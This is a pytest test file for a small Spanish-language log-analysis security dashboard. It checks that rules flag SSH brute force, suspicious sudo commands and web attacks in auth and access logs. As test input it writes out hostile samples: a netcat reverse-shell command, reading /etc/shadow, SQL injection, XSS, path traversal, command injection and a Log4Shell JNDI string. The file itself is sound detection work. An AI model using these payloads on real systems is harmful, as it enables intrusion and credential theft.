import asyncio
from pathlib import Path

import pytest

from app.soc import enrich
from app.soc.analyzer import analizar
from app.soc.parsers import parsear
from app.soc.rules import ejecutar_reglas

SAMPLES = Path(__file__).resolve().parent.parent / "app" / "soc" / "samples"


def _alertas(texto):
    formato, eventos, _ = parsear(texto, anio=2026)
    return ejecutar_reglas(formato, eventos)


def _reglas(alertas):
    return {a.regla for a in alertas}


# ---------- parsers ----------

def test_detecta_formato_auth_y_access():
    assert parsear((SAMPLES / "auth.log").read_text())[0] == "auth"
    assert parsear((SAMPLES / "access.log").read_text())[0] == "access"
    assert parsear("hola mundo\nesto no es un log")[0] == "desconocido"


def test_parsea_syslog_iso():
    linea = "2026-12-01T03:12:44.123456-03:00 srv sshd[812]: Failed password for root from 203.0.113.9 port 4022 ssh2"
    _, eventos, _ = parsear(linea)
    assert eventos[0].tipo == "ssh_fallido"
    assert eventos[0].ip == "203.0.113.9"
    assert eventos[0].timestamp.hour == 3


# ---------- reglas auth ----------

def _fallos(ip, n, usuario="root", inicio=0):
    return [f"Dec  1 03:{(inicio + i) // 60:02d}:{(inicio + i) % 60:02d} srv sshd[1]: Failed password for {usuario} from {ip} port 1 ssh2"
            for i in range(n)]


def test_fuerza_bruta_respeta_umbral():
    assert "fuerza_bruta_ssh" not in _reglas(_alertas("\n".join(_fallos("203.0.113.1", 4))))
    assert "fuerza_bruta_ssh" in _reglas(_alertas("\n".join(_fallos("203.0.113.1", 5))))


def test_password_spraying_por_usuarios_distintos():
    lineas = [f"Dec  1 03:00:0{i} srv sshd[1]: Invalid user u{i} from 198.51.100.7 port 1" for i in range(6)]
    alertas = _alertas("\n".join(lineas))
    assert _reglas(alertas) == {"password_spraying"}
    assert alertas[0].mitre_id == "T1110.003"


def test_login_exitoso_tras_fallos_es_critico():
    lineas = _fallos("192.0.2.9", 4, "deploy") + [
        "Dec  1 03:05:00 srv sshd[1]: Accepted password for deploy from 192.0.2.9 port 1 ssh2"]
    critica = [a for a in _alertas("\n".join(lineas)) if a.regla == "login_tras_fallos"]
    assert len(critica) == 1
    assert critica[0].severidad == "critica" and critica[0].usuario == "deploy"


def test_login_exitoso_sin_fallos_previos_no_alerta():
    linea = "Dec  1 03:05:00 srv sshd[1]: Accepted publickey for maxi from 10.0.0.5 port 1 ssh2"
    assert _alertas(linea) == []


@pytest.mark.parametrize("comando,titulo", [
    ("/usr/sbin/useradd -m -s /bin/bash x", "Creación/modificación de cuentas"),
    ("/bin/bash", "Shell de root vía sudo"),
    ("/usr/bin/nc 10.0.0.1 4444 -e /bin/sh", "Posible reverse shell"),
    ("/usr/bin/cat /etc/shadow", "Acceso a /etc/shadow"),
])
def test_sudo_sospechoso(comando, titulo):
    linea = f"Dec  1 03:05:00 srv sudo:   bob : TTY=pts/0 ; PWD=/home/bob ; USER=root ; COMMAND={comando}"
    assert [a.titulo for a in _alertas(linea)] == [titulo]


def test_sudo_normal_no_alerta():
    linea = "Dec  1 03:05:00 srv sudo:   bob : TTY=pts/0 ; PWD=/home/bob ; USER=root ; COMMAND=/usr/bin/apt update"
    assert _alertas(linea) == []


# ---------- reglas web ----------

def _req(path, status=200, ua="Mozilla/5.0", ip="203.0.113.5"):
    return f'{ip} - - [01/Dec/2026:10:00:00 -0300] "GET {path} HTTP/1.1" {status} 100 "-" "{ua}"'


@pytest.mark.parametrize("path,regla", [
    ("/item?id=1%27%20OR%20%271%27%3D%271", "sqli"),
    ("/item?id=1%2520UNION%2520SELECT%2520NULL--", "sqli"),          # doble encoding
    ("/buscar?q=%3Cscript%3Ealert(1)%3C/script%3E", "xss"),
    ("/static/..%2F..%2Fetc%2Fpasswd", "path_traversal"),
    ("/ping?host=127.0.0.1;whoami", "cmd_injection"),
    ("/.env", "archivos_sensibles"),
])
def test_firmas_web(path, regla):
    assert regla in _reglas(_alertas(_req(path)))


def test_trafico_normal_no_alerta():
    lineas = [_req(p) for p in ["/", "/gastos", "/peliculas?pagina=2", "/static/app.css", "/grupo/abc-123"]]
    assert _alertas("\n".join(lineas)) == []


def test_log4shell_en_user_agent():
    alertas = _alertas(_req("/", ua="${jndi:ldap://x.example/a}"))
    assert alertas[0].regla == "log4shell" and alertas[0].severidad == "critica"


def test_xss_con_respuesta_200_sube_severidad():
    ok = _alertas(_req("/q=%3Cscript%3E", 200))
    bloqueado = _alertas(_req("/q=%3Cscript%3E", 403))
    assert ok[0].severidad == "alta"
    assert bloqueado[0].severidad == "media"


def test_escaner_y_fuzzing():
    lineas = [_req(f"/ruta{i}", 404, ua="gobuster/3.6") for i in range(25)]
    assert {"escaner", "fuzzing"} <= _reglas(_alertas("\n".join(lineas)))


# ---------- analizador / enriquecimiento ----------

def test_analisis_completo_de_ejemplo_genera_reporte():
    r = asyncio.run(analizar((SAMPLES / "auth.log").read_text()))
    assert r.nivel_riesgo == "critica"
    assert r.ips[0].ip == "192.0.2.77"          # la IP que logró entrar es la de mayor riesgo
    assert "T1078" in r.reporte_md and "Acción recomendada" in r.reporte_md
    assert r.timeline


def test_ips_reservadas_no_se_consultan(monkeypatch):
    monkeypatch.setenv("ABUSEIPDB_API_KEY", "x")

    async def no_deberia_llamarse(*a, **k):
        raise AssertionError("no se debe consultar una IP privada")
    monkeypatch.setattr(enrich, "_abuseipdb", no_deberia_llamarse)
    reps = asyncio.run(enrich.enriquecer(["10.0.0.5", "192.168.1.1", "203.0.113.9"]))
    assert all(r.privada for r in reps.values())


def test_api_caida_no_rompe_el_analisis(monkeypatch):
    monkeypatch.setenv("ABUSEIPDB_API_KEY", "x")
    monkeypatch.delenv("VIRUSTOTAL_API_KEY", raising=False)

    async def falla(*a, **k):
        raise TimeoutError()
    monkeypatch.setattr(enrich, "_abuseipdb", falla)
    rep = asyncio.run(enrich.enriquecer(["8.8.8.8"]))["8.8.8.8"]
    assert rep.errores and rep.veredicto == "sin datos"


def test_veredictos():
    assert enrich.Reputacion("1.1.1.1", abuse_score=90).veredicto == "maliciosa"
    assert enrich.Reputacion("1.1.1.1", abuse_score=30).veredicto == "sospechosa"
    assert enrich.Reputacion("1.1.1.1", abuse_score=0, vt_maliciosos=0).veredicto == "sin reportes"


# ---------- rutas ----------

def test_pagina_soc(client):
    r = client.get("/soc")
    assert r.status_code == 200 and "Mini-SOC" in r.text


def test_analizar_ejemplo(client):
    r = client.post("/soc/analizar", data={"ejemplo": "access"})
    assert r.status_code == 200
    assert "Log4Shell" in r.text and "T1190" in r.text


def test_analizar_archivo_subido(client):
    contenido = "\n".join(_fallos("203.0.113.1", 6)).encode()
    r = client.post("/soc/analizar", files={"archivo": ("auth.log", contenido, "text/plain")})
    assert r.status_code == 200 and "Fuerza bruta SSH" in r.text


def test_evidencia_maliciosa_se_escapa(client):
    """Un log con payloads XSS no debe ejecutarse en el propio dashboard."""
    r = client.post("/soc/analizar", data={"texto": _req("/q=<script>alert(1)</script>")})
    assert "<script>alert(1)</script>" not in r.text
    assert "&lt;script&gt;" in r.text


def test_rechaza_binarios_y_formato_desconocido(client):
    r = client.post("/soc/analizar", files={"archivo": ("x.log", b"\x00\x01\x02", "application/octet-stream")})
    assert "binario" in r.text
    r = client.post("/soc/analizar", data={"texto": "esto no es un log"})
    assert "No encontré eventos analizables" in r.text


def test_ejemplo_inexistente_no_lee_archivos(client):
    assert client.get("/soc/ejemplo/..%2F..%2Fmain.py").status_code == 404
    assert client.post("/soc/analizar", data={"ejemplo": "../../main.py"}).status_code == 400


def test_rate_limit(client):
    from app.soc import routes
    routes._peticiones.clear()
    codigos = [client.post("/soc/analizar", data={"ejemplo": "auth"}).status_code for _ in range(routes.RATE_LIMIT + 1)]
    assert codigos[-1] == 429
    routes._peticiones.clear()


# ---------- formatos nuevos ----------

UVICORN = '''INFO:     127.0.0.1:61978 - "POST /soc/analizar HTTP/1.1" 200 OK
INFO:     203.0.113.7:50001 - "GET /grupo/1%27%20OR%20%271%27%3D%271 HTTP/1.1" 200 OK
INFO:     203.0.113.7:50002 - "GET /static/..%2F..%2Fetc%2Fpasswd HTTP/1.1" 404 Not Found
INFO:     127.0.0.1:53467 - "GET /gastos HTTP/1.1" 200 OK'''


def test_log_de_uvicorn():
    formato, eventos, total = parsear(UVICORN)
    assert formato == "uvicorn" and total == 4 and len(eventos) == 4
    assert eventos[1].ip == "203.0.113.7" and eventos[1].datos["status"] == 200
    reglas = _reglas(ejecutar_reglas(formato, eventos))
    assert {"sqli", "path_traversal"} <= reglas


def test_log_de_uvicorn_con_fecha_y_ipv6():
    linea = '2026-12-02 15:07:01,123 INFO: [::1]:61978 - "GET /admin HTTP/1.1" 404 Not Found'
    formato, eventos, _ = parsear(linea + "\n" + linea)
    assert formato == "uvicorn" and eventos[0].timestamp.hour == 15 and eventos[0].ip == "::1"


def test_log_generico_con_fallos():
    lineas = [f"2026-12-02 10:00:{i:02d} app[1]: Login failed for user admin from 198.51.100.4" for i in range(6)]
    lineas.append("2026-12-02 10:01:00 app[1]: Login OK for user maxi from 10.0.0.5")
    formato, eventos, _ = parsear("\n".join(lineas))
    assert formato == "generico" and len(eventos) == 7
    alertas = ejecutar_reglas(formato, eventos)
    assert len(alertas) == 1 and alertas[0].ip == "198.51.100.4" and alertas[0].mitre_id == "T1110"


def test_texto_sin_ips_sigue_siendo_desconocido():
    assert parsear("hola\nesto no es un log")[0] == "desconocido"


def test_analizar_log_de_uvicorn_por_http(client):
    r = client.post("/soc/analizar", data={"texto": UVICORN})
    assert r.status_code == 200 and "Uvicorn" in r.text and "SQL injection" in r.text
